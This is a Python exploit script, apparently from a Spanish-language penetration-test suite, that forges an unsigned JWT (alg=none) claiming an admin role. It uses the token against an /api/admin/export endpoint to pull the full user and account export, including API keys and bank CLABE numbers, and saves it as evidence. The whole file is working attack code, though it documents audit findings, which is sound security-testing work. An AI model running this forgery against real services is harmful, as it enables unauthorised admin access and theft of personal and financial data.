#!/usr/bin/env python3
"""
04_jwt_none.py — Post-explotación: forja de JWT + escalada a admin (FINV-004 + FINV-005).
OWASP A02/A01 / WSTG-ATHN-04.  MITRE ATT&CK: T1550 (Use Alternate Auth Material),
T1078 (Valid Accounts).

Se forja un token con alg=none (sin firma) reclamando rol=admin. El verificador
lo acepta (FINV-004b) y el endpoint administrativo confía solo en el claim 'rol'
(FINV-005), por lo que se exfiltra el export completo sin conocer contraseñas.
"""
import json

import requests
from comun import BASE_URL, b64url, guardar_evidencia, titulo


def forjar_jwt_none(sub=99, rol="admin", email="atacante@evil.test"):
    header = {"alg": "none", "typ": "JWT"}
    payload = {"sub": sub, "rol": rol, "email": email, "exp": 9999999999}
    h = b64url(json.dumps(header, separators=(",", ":")).encode())
    p = b64url(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."          # firma vacía


def main():
    titulo("FASE 1 · Post-explotación — JWT alg=none + escalada admin (FINV-004/005)")
    token = forjar_jwt_none()
    print(f"  [+] Token forjado (sin firma):\n      {token}\n")
    h = {"Authorization": f"Bearer {token}"}

    r = requests.get(f"{BASE_URL}/api/admin/export", headers=h, timeout=5)
    print(f"  [+] GET /api/admin/export -> {r.status_code}")
    if r.status_code == 200:
        j = r.json()
        print(f"      EXPORT OBTENIDO: {len(j.get('usuarios', []))} usuarios, "
              f"{len(j.get('cuentas', []))} cuentas (incluye api_keys y CLABEs).")
        guardar_evidencia("jwt_none_escalada_FINV-004-005",
                          {"token_forjado": token, "status": r.status_code, "export": j})
    else:
        print(f"      respuesta: {r.text[:200]}")
        guardar_evidencia("jwt_none_escalada_FINV-004-005",
                          {"token_forjado": token, "status": r.status_code,
                           "respuesta": r.text[:200]})


if __name__ == "__main__":
    main()
